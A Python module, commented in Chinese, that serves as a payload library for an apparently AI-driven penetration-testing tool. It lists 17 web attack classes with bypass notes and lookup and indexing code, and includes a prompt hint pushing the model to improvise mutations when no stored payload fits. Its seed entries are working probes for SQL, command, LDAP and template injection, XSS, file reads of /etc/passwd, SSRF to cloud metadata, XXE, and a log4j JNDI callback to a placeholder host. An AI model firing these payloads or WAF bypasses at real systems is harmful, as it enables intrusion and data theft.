"""P4-01 · payload 字典（冻结 1.0）——弹药与语境先验，不是能力边界。

定位三句（PROMPT-FINAL-2026-12-14 §3，逐字冻结，改一个字都算改语料）::

    本库是弹药与语境先验，不替代即兴构造。
    执行顺序：查库 → 不通则即兴变异 → 成功后回流（S5-06 ③）。
    "库里没有" ≠ "打不了"。

任何把库里没有当成打不了判断都是错的。

为什么写在顶上
--------------
字典最容易坏的方式不是条目写错，而是被当成穷举清单：查一圈没命中就把目标判成
「打不了」，本来一次即兴变异能拿下的点被放弃。所以公开面刻意围绕「查 → 变异 →
回流」设计：:func:`lookup` 不命中只返回空列表（**不是否决票**），
:data:`FALLBACK_HINT` 是配套的固定提示语，必须原样进模型上下文；
:func:`is_ammo_only` 用真断言把「不替代即兴」钉在代码里，不是注释口号。

内容
----
1. :data:`PAYLOAD_CLASSES` 17 类真实攻面 + :data:`PAYLOAD_CLASS_ALIASES` 别名收口；
2. :data:`CONTEXT_KEYS` 五维语境 sink/quote/error_visible/waf/bypass_hint，与
   P4-03 的 precondition 一一对齐；``bypass_hint`` 讲的是「这类怎么变形才有效」，
   **是给即兴用的，不是给库用的**；
3. :data:`EVIDENCE_RECIPE` 四个证据组字段各自「从一次尝试的哪一步取」，取值域
   继承 ``services.evidence_schema``（S1-03 冻结），本模块不留枚举副本；
4. :data:`INDEX_AXES` + :func:`index_key` / :func:`build_index` / :func:`lookup`
   四维索引（类别/语境/waf/目标指纹），键序与 S5-06 复用同一顺序；
5. :data:`SEED_ENTRIES` 每类至少一条能真跑的手工弹药，供离线自测与语料对照
   （全量语料由 P4-02 的 ``data/payload-corpus/*`` 供料）。

与 evidence_schema 的分工（不许改那个文件）
------------------------------------------
``evidence_recipe`` 的取值域只能来自 ``EvidenceGroup.to_recipe()`` →
``EvidenceRecipe``：evidence_type / capture_* / diff_policy / identity_switch /
delta 全部由 schema 侧的 Enum 与模型收口。本字典只负责「四个字段分别在哪一步
取到」，不重新定义任何枚举；:func:`recipe_matches_schema` 读
``EvidenceGroup.model_fields`` 做真比对，字典与 schema 一旦错位就抛错。

边界：P4-02 造语料 / P4-03 标语境 / S5-06 回流都只**读**本模块的常量与键序；本模块不读它们的产物，也不执行请求、不判漏洞成立。

真实用法::

    from app.payload.payload_dict import build_index, hint_when_empty, lookup

    index = build_index(corpus_items)            # 语料条目（含 class + context）
    hits = lookup(index, "sqli", {"sink": "sql", "quote": "single"})
    note = hint_when_empty(hits)                 # 命中 ""，不命中 FALLBACK_HINT
    if not hits:
        # 走即兴：按 sink/quote/bypass_hint 变形；成功后写回语料（S5-06 ③）
        ...
"""
from __future__ import annotations

from typing import Any, Iterable, Mapping, Sequence

#: 字典版本号（冻结后只做兼容性新增，不改既有条目的语义）
DICT_VERSION = "1.0"

#: 冻结日期（与 PROMPT-FINAL / ACCEPTANCE 同批，留字符串方便报告层直接引用）
FROZEN_AT = "2026-12-14"

#: 不命中时给调用方的固定提示语 —— 必须原样进模型上下文，不许改写成「打不了」
FALLBACK_HINT = "库里没有 → 即兴变异 → 成功后回流"

#: 攻击类别（按真实攻面切分；语料条目的 ``class`` 必须落在这里或被别名解析到这里）
PAYLOAD_CLASSES: tuple[str, ...] = (
    "sqli",
    "nosqli",
    "xss",
    "cmdi",
    "lfi",
    "path_traversal",
    "ssrf",
    "xxe",
    "deserialization",
    "upload",
    "ssti",
    "open_redirect",
    "log4j",
    "ldap",
    "xpath",
    "crlf",
    "graphql",
)

#: 类别说明：一句话讲清这一类到底打的是什么面（报告层与 prompt 直接引用）
PAYLOAD_CLASS_NOTES: dict[str, str] = {
    "sqli": "SQL 拼接点：布尔/报错/延时/堆叠；先看 quote 与 error_visible 再选形态",
    "nosqli": "Mongo/NoSQL 操作符注入：把等值比较改成 $ne/$gt/$regex",
    "xss": "HTML/属性/JS 三种落点打断方式不同；存储型要二次访问确认",
    "cmdi": "命令拼接点：分隔符/子命令/反引号；无回显走 OAST 外带",
    "lfi": "文件包含：伪协议 + 日志投毒 + 会话文件，先判包含点而非路径",
    "path_traversal": "路径穿越：编码与规范化差异（%2f / ..;/ / 双重编码）",
    "ssrf": "服务端发起请求：回环/内网段/云元数据/gopher 打内层协议",
    "xxe": "XML 外部实体：文件读取 + OAST 外带 + 盲注走参数实体",
    "deserialization": "反序列化：gadget 链可用性决定成败，字节流不可手搓",
    "upload": "文件上传：解析器差异（双扩展名 / .htaccess / Content-Type）",
    "ssti": "模板注入：先判表达式求值（7*7=49），再逐层摸到对象链",
    "open_redirect": "跳转参数：协议相对 //host 与白名单绕过决定可用性",
    "log4j": "日志/查找替换注入：${jndi:...} 外带，注意各层嵌套绕过",
    "ldap": "LDAP 过滤器注入：括号与通配打断过滤器结构",
    "xpath": "XPath 注入：布尔恒真与节点枚举，错误回显决定形态",
    "crlf": "响应头注入：CRLF 拆出额外头/体，注意中间层规范化",
    "graphql": "GraphQL：内省 + 批量查询 + 别名爆破，注意查询深度限制",
}

#: 语料别名 → 冻结类别（P4-02/P4-03 的标注口径不必和这里逐字一样）
PAYLOAD_CLASS_ALIASES: dict[str, str] = {
    "sql_injection": "sqli",
    "nosql": "nosqli",
    "cross_site_scripting": "xss",
    "command_injection": "cmdi",
    "os_command": "cmdi",
    "shell_injection": "cmdi",
    "local_file_inclusion": "lfi",
    "traversal": "path_traversal",
    "directory_traversal": "path_traversal",
    "file_upload": "upload",
    "unrestricted_upload": "upload",
    "template_injection": "ssti",
    "redirect": "open_redirect",
    "log4shell": "log4j",
    "ldap_injection": "ldap",
    "header_injection": "crlf",
}

#: 五维语境键（顺序即索引与 prompt 的汇报顺序，与 P4-03 完全一致）
CONTEXT_KEYS: tuple[str, ...] = ("sink", "quote", "error_visible", "waf", "bypass_hint")

#: 语境维缺失时的占位值（「没标」与「标了 unknown」是两件事，不能混）
CONTEXT_UNSET = "unset"

#: WAF 维的未知取值（PROMPT §3：未知填 unknown）
WAF_UNKNOWN = "unknown"

#: 四维索引轴：类别 + 语境 + waf + 目标指纹（顺序与 S5-06 复用同一顺序）
INDEX_AXES: tuple[str, ...] = ("class", "context", "waf", "target_fp")


# --------------------------------------------------------------------------- 归一
def _norm(value: Any) -> str:
    """通用归一：去空白、转小写、空值落空串。"""
    return "" if value is None else str(value).strip().lower()


def _norm_scalar(value: Any) -> str:
    """语境维归一：布尔落 ``true``/``false``，其余走字符串小写。"""
    if isinstance(value, bool):
        return "true" if value else "false"
    return _norm(value) or CONTEXT_UNSET


def _norm_class(value: Any) -> str:
    """类别归一：别名解析到 :data:`PAYLOAD_CLASSES` 里的冻结名。"""
    raw = _norm(value)
    return PAYLOAD_CLASS_ALIASES.get(raw, raw)


def normalize_context(ctx: Mapping[str, Any] | None) -> dict[str, str]:
    """把任意写法的语境归一成「五维俱全」的字典（缺维落 ``unset``）。"""
    source: Mapping[str, Any] = ctx if isinstance(ctx, Mapping) else {}
    return {dim: _norm_scalar(source.get(dim)) for dim in CONTEXT_KEYS}


def describe_class(cls: str) -> str:
    """类别的攻面说明；未知类别抛 ``ValueError``（消息里带合法清单）。"""
    name = _norm_class(cls)
    try:
        return PAYLOAD_CLASS_NOTES[name]
    except KeyError:
        raise ValueError(f"未知攻击类别 {cls!r}；已知类别 {PAYLOAD_CLASSES}") from None


# ------------------------------------------------ evidence_recipe（继承冻结 schema）
#: ``evidence_recipe``：四个证据组字段分别「从一次尝试的哪一步取」
#:
#: 键与 ``services.evidence_schema.EvidenceGroup`` 的四个冻结字段一一对应；值不是
#: 自由描述，而是**取值步骤**：第几步、取哪次观测、为什么必须与另一次不同。
EVIDENCE_RECIPE: dict[str, str] = {
    "baseline_ref": (
        "第 1 步「基线」：对同一 sink、同一身份先发一次不带载荷的原请求，"
        "取该次观测的 evidence ref（ref_id + kind + locator）；没有变更请求时的那个观测。"
    ),
    "payload_ref": (
        "第 3 步「载荷」：把查库命中或即兴变异后的 payload 打进同一参数，"
        "取这次观测的 evidence ref；必须与基线同 kind（同观测通道）、不同 locator。"
    ),
    "expected_delta": (
        "第 4 步「差异」：基线与载荷的响应按 DiffPolicy 逐字段比，取成立的"
        "「字段-判据」布尔式集合；只写 unchanged 不算主张差异，越权类判据必须配身份对。"
    ),
    "identity_pair": (
        "第 2 步「换身份」：越权类尝试取甲（原会话 role_a）与乙（换会话 role_b）两个"
        " identity ref；非越权尝试留空，禁止拿同一个 session 冒充两个人。"
    ),
}

#: ``EVIDENCE_RECIPE`` 的字段名有序元组（由字典自身派生，一一对应不会漂）
EVIDENCE_RECIPE_FIELDS: tuple[str, ...] = tuple(EVIDENCE_RECIPE)


def _schema_module() -> Any:
    """取运行时冻结 schema 模块（lazy import：导入字典时不连带拉起运行时）。"""
    try:
        from services import evidence_schema  # type: ignore[import-not-found]
    except ImportError as exc:  # 典型原因：ai-platform 不在 sys.path 上
        raise RuntimeError(
            "读不到 services.evidence_schema：请在 ai-platform/ 下运行"
            "（pytest 由 conftest 兜 sys.path）"
        ) from exc
    return evidence_schema


def evidence_group_fields() -> Mapping[str, Any]:
    """``EvidenceGroup.model_fields`` —— ``evidence_recipe`` 字段表的唯一真源。"""
    return _schema_module().EvidenceGroup.model_fields


def recipe_matches_schema(recipe: Mapping[str, Any] | None = None) -> bool:
    """真校验 ``evidence_recipe`` 的字段表与冻结 schema 是否一致。

    比对对象是 ``services.evidence_schema.EvidenceGroup.model_fields`` 与
    ``EVIDENCE_GROUP_FIELDS``（活的模型字段表，不是字典里另抄的一份）。四种错位
    都抛 ``ValueError``：schema 缺冻结字段、字典缺字段、字典多出自造字段、
    取值步骤是空串。另校验取值域来源（``EvidenceRecipe`` / ``to_recipe`` 仍在
    schema 里），否则「继承 to_recipe 的取值域」这句话就不成立。

    ``recipe`` 只用于校验另一份副本（测试里删字段用），缺省校验真字典。
    """
    schema = _schema_module()
    fields = schema.EvidenceGroup.model_fields
    frozen = tuple(schema.EVIDENCE_GROUP_FIELDS)
    candidate: dict[str, Any] = dict(EVIDENCE_RECIPE if recipe is None else recipe)

    missing_in_schema = [name for name in frozen if name not in fields]
    if missing_in_schema:
        raise ValueError(
            f"EvidenceGroup 缺冻结字段 {missing_in_schema}：schema 不再是四字段，字典拒绝继承"
        )
    missing = [name for name in frozen if name not in candidate]
    if missing:
        raise ValueError(f"EVIDENCE_RECIPE 缺字段 {missing}：四个字段都必须写清「从哪一步取」")
    extra = sorted(set(candidate) - set(frozen))
    if extra:
        raise ValueError(f"EVIDENCE_RECIPE 多出字段 {extra}：schema 里没有这些字段，不许自造")
    empty = [name for name, how in candidate.items() if not isinstance(how, str) or not how.strip()]
    if empty:
        raise ValueError(f"EVIDENCE_RECIPE 的取值步骤为空: {empty}")
    for attr in ("EvidenceRecipe", "to_recipe"):
        if not hasattr(schema, attr):
            raise ValueError(f"schema 缺 {attr}：evidence_recipe 的取值域没有来源")
    return True


# --------------------------------------------------------------------------- 索引
def _context_of(item: Mapping[str, Any]) -> Mapping[str, Any]:
    """条目里的语境：``context`` / ``precondition`` / ``ctx`` 三种写法都认。"""
    for key in ("context", "precondition", "ctx"):
        value = item.get(key)
        if isinstance(value, Mapping):
            return value
    return {}


def _ctx_pairs(value: Any) -> dict[str, str] | None:
    """索引键里的语境元组 → 字典；形状不对返回 ``None``（查库时跳过坏键）。"""
    if not isinstance(value, tuple):
        return None
    pairs: dict[str, str] = {}
    for pair in value:
        if not (isinstance(pair, tuple) and len(pair) == 2):
            return None
        pairs[str(pair[0])] = str(pair[1])
    return pairs


def index_key(item: Mapping[str, Any]) -> tuple[str, tuple[tuple[str, str], ...], str, str]:
    """``(class, context, waf, target_fp)`` 四元组 —— 同一条目永远得到同一个键。

    ``context`` 是五维 ``((维, 值), ...)``，顺序固定为 :data:`CONTEXT_KEYS`，缺维
    落 ``unset``；``waf`` 顶层字段优先、其次语境里的 waf 维、都没有落 ``unknown``
    （轴与语境维同源）；``target_fp`` 是目标指纹（S5-06 回流写入）。键是纯不可变
    值：可直接做 ``dict`` 键，也可跨进程比较。
    """
    if not isinstance(item, Mapping):
        raise TypeError(f"index_key 需要 Mapping 条目，收到 {type(item).__name__}")
    cls = _norm_class(item.get("class", item.get("payload_class", "")))
    ctx = normalize_context(_context_of(item))
    waf = _norm(item.get("waf")) or ctx["waf"]
    if waf == CONTEXT_UNSET:
        waf = WAF_UNKNOWN
    target_fp = _norm(item.get("target_fp", item.get("target_fingerprint", "")))
    return (cls, tuple((dim, ctx[dim]) for dim in CONTEXT_KEYS), waf, target_fp)


def build_index(items: Iterable[Mapping[str, Any]]) -> dict[tuple, list[dict]]:
    """把语料条目编成四维索引；键相同的条目进同一个桶（保持输入顺序）。"""
    index: dict[tuple, list[dict]] = {}
    for item in items:
        if not isinstance(item, Mapping):
            raise TypeError(f"build_index 只吃 Mapping，收到 {type(item).__name__}")
        row = dict(item)
        index.setdefault(index_key(row), []).append(row)
    return index


def lookup(
    index: Mapping[tuple, Any],
    cls: str,
    ctx: Mapping[str, Any] | None = None,
) -> list[dict]:
    """按类别 + 语境查库，返回候选条目的浅拷贝列表。

    语境只按**调用方给出的维**过滤：``{"sink": "sql"}`` 不会因为没给 ``quote``
    就漏掉 ``quote=single`` 的条目；给了的维必须逐字相等（归一后比较）。

    不命中返回 ``[]`` —— 这只是「这一格还空着」，**不是**「目标打不了」；调用方
    必须把 :data:`FALLBACK_HINT` 一起带进模型上下文，转入即兴变异。同一 ``id``
    在多个语境键下出现时只返回一次。
    """
    wanted_cls = _norm_class(cls)
    wanted_ctx = {
        dim: value for dim, value in normalize_context(ctx).items() if value != CONTEXT_UNSET
    }
    hits: list[dict] = []
    seen: set[str] = set()
    for key, bucket in index.items():
        if not isinstance(key, tuple) or len(key) != len(INDEX_AXES):
            continue
        if _norm_class(key[0]) != wanted_cls:
            continue
        key_ctx = _ctx_pairs(key[1])
        if key_ctx is None:
            continue
        if any(key_ctx.get(dim) != value for dim, value in wanted_ctx.items()):
            continue
        entries = bucket if isinstance(bucket, (list, tuple)) else [bucket]
        for entry in entries:
            if not isinstance(entry, Mapping):
                continue
            row = dict(entry)
            marker = row.get("id")
            if isinstance(marker, str) and marker:
                if marker in seen:
                    continue
                seen.add(marker)
            hits.append(row)
    return hits


def hint_when_empty(hits: Sequence[Mapping[str, Any]]) -> str:
    """命中返回空串，不命中返回 :data:`FALLBACK_HINT`（调用方直接拼进 prompt）。"""
    return "" if hits else FALLBACK_HINT


def coverage_by_class(index: Mapping[tuple, Any]) -> dict[str, int]:
    """各类别在索引里的条目数（报告层看覆盖用；**不是**能力判定表）。"""
    counts: dict[str, int] = {name: 0 for name in PAYLOAD_CLASSES}
    for key, bucket in index.items():
        if not isinstance(key, tuple) or not key:
            continue
        name = _norm_class(key[0])
        if name not in counts:
            continue
        counts[name] += len(bucket) if isinstance(bucket, (list, tuple)) else 1
    return counts


def is_ammo_only() -> bool:
    """语义声明：本库只是弹药与语境先验，恒返回 ``True``。

    不是空口号 —— 返回前用真断言核对：三句定位确实在模块 docstring 里、
    ``FALLBACK_HINT`` 确实指向即兴、``bypass_hint`` 确实在语境维里、
    ``target_fp`` 确实在索引末轴。
    """
    doc = __doc__ or ""
    assert "本库是弹药与语境先验，不替代即兴构造。" in doc
    assert "执行顺序：查库 → 不通则即兴变异 → 成功后回流（S5-06 ③）。" in doc
    assert '"库里没有" ≠ "打不了"' in doc
    assert "任何把库里没有当成打不了判断都是错的" in doc
    assert "即兴" in FALLBACK_HINT and "回流" in FALLBACK_HINT
    assert "bypass_hint" in CONTEXT_KEYS
    assert INDEX_AXES[-1] == "target_fp"
    return True


# ------------------------------------------------------------------- 手工弹药基线
#: 每类至少一条能真跑的手工弹药（离线自测 + 新语料对照基线）。
#: 字段与 P4-02 语料同构：``class`` / ``context``(五维) / ``waf`` / ``target_fp`` /
#: ``payload`` / ``note``；``note`` 写「命中也别急着下结论」的判据。
SEED_ENTRIES: tuple[dict[str, Any], ...] = (
    {"id": "seed-sqli-001", "class": "sqli", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "sql", "quote": "single", "error_visible": True, "bypass_hint": "comment"},
     "payload": "' OR 1=1-- -",
     "note": "恒真布尔：先看行数/状态码差异再谈报错；被拦换 /**/ 与大小写"},
    {"id": "seed-sqli-002", "class": "sqli", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "sql", "quote": "none", "error_visible": False, "bypass_hint": "time"},
     "payload": "1 AND SLEEP(5)",
     "note": "无回显走延时：必须与基线耗时同通道比较，单次命中不算数"},
    {"id": "seed-nosqli-001", "class": "nosqli", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "nosql", "quote": "none", "error_visible": True, "bypass_hint": "operator"},
     "payload": '{"$ne": null}',
     "note": "JSON 体里把等值改成操作符；先确认后端真在解 JSON"},
    {"id": "seed-xss-001", "class": "xss", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "html", "quote": "double", "error_visible": False, "bypass_hint": "tag-break"},
     "payload": "<img src=x onerror=alert(1)>",
     "note": "文本落点：先确认尖括号是否被实体化，再谈事件属性"},
    {"id": "seed-xss-002", "class": "xss", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "html_attr", "quote": "double", "error_visible": False, "bypass_hint": "quote-break"},
     "payload": '" onmouseover=alert(1) x="',
     "note": "属性落点：闭合引号 + 新属性；有 CSP 时先看 report-only"},
    {"id": "seed-cmdi-001", "class": "cmdi", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "shell", "quote": "none", "error_visible": True, "bypass_hint": "separator"},
     "payload": "; id",
     "note": "命中后立刻换无害探针，确认执行的是同一 shell"},
    {"id": "seed-cmdi-002", "class": "cmdi", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "shell", "quote": "double", "error_visible": False, "bypass_hint": "substitution"},
     "payload": "$(id)",
     "note": "引号内走子命令替换；无回显时用 OAST 域名外带"},
    {"id": "seed-lfi-001", "class": "lfi", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "include", "quote": "none", "error_visible": True, "bypass_hint": "traversal"},
     "payload": "../../../../etc/passwd",
     "note": "包含点不是读取点：命中要看被包含文件内容出现在哪里"},
    {"id": "seed-traversal-001", "class": "path_traversal", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "path", "quote": "none", "error_visible": False, "bypass_hint": "encoding"},
     "payload": "..%2f..%2fWEB-INF/web.xml",
     "note": "编码差异决定成败：%2f / ..;/ / 双重编码逐个试，别停在一次失败"},
    {"id": "seed-ssrf-001", "class": "ssrf", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "url_fetch", "quote": "none", "error_visible": True, "bypass_hint": "loopback"},
     "payload": "http://127.0.0.1:PORT/",
     "note": "回环先探；通内网再试 169.254.169.254 元数据与 gopher"},
    {"id": "seed-xxe-001", "class": "xxe", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "xml_parser", "quote": "none", "error_visible": True, "bypass_hint": "entity"},
     "payload": '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>',
     "note": "回显读文件；不回显就把实体指向 OAST_DOMAIN 做盲带外"},
    {"id": "seed-deser-001", "class": "deserialization", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "deserializer", "quote": "none", "error_visible": False, "bypass_hint": "gadget-chain"},
     "payload": "SERIAL_BLOB",
     "note": "字节流靠工具生成（ysoserial/phpggc）；库只记该走哪条链，不背串"},
    {"id": "seed-upload-001", "class": "upload", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "file_write", "quote": "none", "error_visible": True, "bypass_hint": "double-extension"},
     "payload": "shell.php.jpg",
     "note": "判命中的是「上传后能访问且被解析」，不是上传成功的提示"},
    {"id": "seed-ssti-001", "class": "ssti", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "template", "quote": "none", "error_visible": True, "bypass_hint": "arithmetic"},
     "payload": "{{7*7}}",
     "note": "回显 49 才算模板求值；不回显试 ${7*7} 与 #{7*7} 判引擎"},
    {"id": "seed-redirect-001", "class": "open_redirect", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "redirect", "quote": "none", "error_visible": False, "bypass_hint": "scheme-relative"},
     "payload": "//OAST_DOMAIN/",
     "note": "看 Location 头是否真的指出去；白名单绕过再试 @ 与反斜杠"},
    {"id": "seed-log4j-001", "class": "log4j", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "log", "quote": "none", "error_visible": False, "bypass_hint": "lookup-nesting"},
     "payload": "${jndi:ldap://OAST_DOMAIN/a}",
     "note": "外带先看 DNS 到没到；被拦就上 ${${lower:j}ndi:...} 这类嵌套"},
    {"id": "seed-ldap-001", "class": "ldap", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "ldap", "quote": "none", "error_visible": True, "bypass_hint": "filter-break"},
     "payload": "*)(uid=*))(|(uid=*",
     "note": "括号平衡决定过滤器结构是否被打断"},
    {"id": "seed-xpath-001", "class": "xpath", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "xpath", "quote": "single", "error_visible": True, "bypass_hint": "boolean"},
     "payload": "' or '1'='1",
     "note": "恒真先判注入点，再枚举节点名"},
    {"id": "seed-crlf-001", "class": "crlf", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "header", "quote": "none", "error_visible": False, "bypass_hint": "encoding"},
     "payload": "%0d%0aSet-Cookie:aias=1",
     "note": "看响应头里是否多出一条；中间层常把裸 CRLF 规范化掉"},
    {"id": "seed-graphql-001", "class": "graphql", "waf": WAF_UNKNOWN, "target_fp": "",
     "context": {"sink": "graphql", "quote": "none", "error_visible": True, "bypass_hint": "introspection"},
     "payload": "{__schema{types{name}}}",
     "note": "内省被关就靠字段名爆破与错误信息回推 schema"},
)

__all__ = [
    "CONTEXT_KEYS",
    "CONTEXT_UNSET",
    "DICT_VERSION",
    "EVIDENCE_RECIPE",
    "EVIDENCE_RECIPE_FIELDS",
    "FALLBACK_HINT",
    "FROZEN_AT",
    "INDEX_AXES",
    "PAYLOAD_CLASSES",
    "PAYLOAD_CLASS_ALIASES",
    "PAYLOAD_CLASS_NOTES",
    "SEED_ENTRIES",
    "WAF_UNKNOWN",
    "build_index",
    "coverage_by_class",
    "describe_class",
    "evidence_group_fields",
    "hint_when_empty",
    "index_key",
    "is_ammo_only",
    "lookup",
    "normalize_context",
    "recipe_matches_schema",
]
